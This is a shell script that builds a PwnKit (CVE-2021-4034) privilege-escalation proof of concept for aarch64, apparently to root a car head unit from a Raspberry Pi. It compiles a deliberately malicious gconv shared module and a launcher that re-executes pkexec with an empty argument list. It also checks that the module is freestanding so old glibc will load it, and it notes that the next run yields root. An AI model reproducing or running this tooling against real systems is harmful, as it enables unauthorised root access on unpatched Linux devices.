#!/bin/sh
# build_pwnkit.sh — build the CVE-2021-4034 PoC for aarch64, ON THE PI (car-day pre-flight).
# The HU has no compiler; the Pi's cross-toolchain (proven with earlier exploit payloads) does.
# Output: pwnkit_static (launcher) + pwnkit_gconv.so (evil gconv module), next to this script,
# where root_pwnkit_v5_ssh.py / root_pwnkit_v5_gconv.py expect them.
set -eu
HERE="$(cd "$(dirname "$0")" && pwd)"
SRC="$HERE/pwnkit_gconv.c"   # copy tools/re/pwnkit_gconv.c next to this, or adjust path
[ -f "$SRC" ] || SRC="$HERE/../re/pwnkit_gconv.c"
[ -f "$SRC" ] || { echo "cannot find pwnkit_gconv.c (put it next to this script)"; exit 1; }

# Pick whatever aarch64 gcc the Pi has. If building natively on an aarch64 Pi, CC=cc works.
CC="${CC:-aarch64-linux-gnu-gcc}"
command -v "$CC" >/dev/null 2>&1 || CC=cc
echo "[build] using CC=$CC  src=$SRC"

# evil gconv module: FREESTANDING (raw syscalls, no libc/CRT/notes) so glibc 2.21's converter
# dlopen accepts it. -DSHARED selects the module half. Flags strip the things that made the first attempt fail
# ("could not open converter"): GNU-property BTI/PAC notes, CRT, stack-protector; force sysv hash.
"$CC" -shared -fPIC -DSHARED -nostdlib -ffreestanding -fno-stack-protector \
      -mbranch-protection=none -fno-builtin \
      -Wl,--hash-style=sysv -Wl,-z,noexecstack -Wl,-z,norelro \
      -o "$HERE/pwnkit_gconv.so" "$SRC"
# belt-and-suspenders: strip any compiler-emitted GNU-property (BTI/PAC) note that old glibc's
# converter-dlopen might choke on. Harmless if absent.
objcopy --remove-section .note.gnu.property "$HERE/pwnkit_gconv.so" 2>/dev/null || true
strip --strip-unneeded "$HERE/pwnkit_gconv.so" 2>/dev/null || true
# launcher: normal libc (it already ran fine on the HU's glibc 2.21). Re-execs pkexec, argc==0.
"$CC" -O2 -o "$HERE/pwnkit_static" "$SRC"

echo "[build] done:"
ls -la "$HERE/pwnkit_gconv.so" "$HERE/pwnkit_static"
file "$HERE/pwnkit_gconv.so" "$HERE/pwnkit_static" 2>/dev/null || true

echo "[verify] module must export gconv + gconv_init:"
readelf -sW "$HERE/pwnkit_gconv.so" 2>/dev/null | grep -E ' (gconv|gconv_init)$' || { echo "FAIL: missing gconv/gconv_init export"; exit 2; }

echo "[verify] module must have ZERO glibc dependency (the original failure cause):"
NEEDED=$(readelf -dW "$HERE/pwnkit_gconv.so" 2>/dev/null | grep -c 'NEEDED')
GLIBCV=$(readelf -VW "$HERE/pwnkit_gconv.so" 2>/dev/null | grep -c 'GLIBC_')
PROP=$(readelf -nW "$HERE/pwnkit_gconv.so" 2>/dev/null | grep -ci 'GNU_PROPERTY\|BTI\|PAC')
echo "   DT_NEEDED=$NEEDED  GLIBC_version_refs=$GLIBCV  GNU_property_notes=$PROP  (all must be 0)"
if [ "$NEEDED" != 0 ] || [ "$GLIBCV" != 0 ] || [ "$PROP" != 0 ]; then
  echo "FAIL: module still carries a dependency/note that glibc 2.21's converter-dlopen may reject."
  echo "      Inspect readelf -d/-V/-n above; do NOT ship to the Pi until all three are 0."
  exit 3
fi
echo "[build] OK — freestanding module, no deps. Both must be 'ELF ... ARM aarch64'."
echo "[build] Stage next to hu_ed25519 + pi4-ssh.sh; next car window re-fires the b64 runner -> root."
